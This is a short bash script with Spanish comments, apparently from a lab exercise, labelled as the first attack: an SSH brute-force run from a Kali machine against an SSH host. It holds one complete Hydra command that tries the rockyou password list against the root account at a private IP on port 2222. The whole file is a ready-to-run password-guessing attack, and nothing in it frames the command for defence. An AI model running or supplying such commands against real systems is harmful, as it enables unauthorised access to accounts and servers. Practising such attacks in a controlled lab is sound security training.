#!/bin/bash
# Ataque 1: Fuerza bruta SSH con Hydra
# Desde kali-pamplona hacia ssh-pamplona
hydra -l root -P /usr/share/wordlists/rockyou.txt 192.168.174.133 -s 2222 ssh -t 4 -V
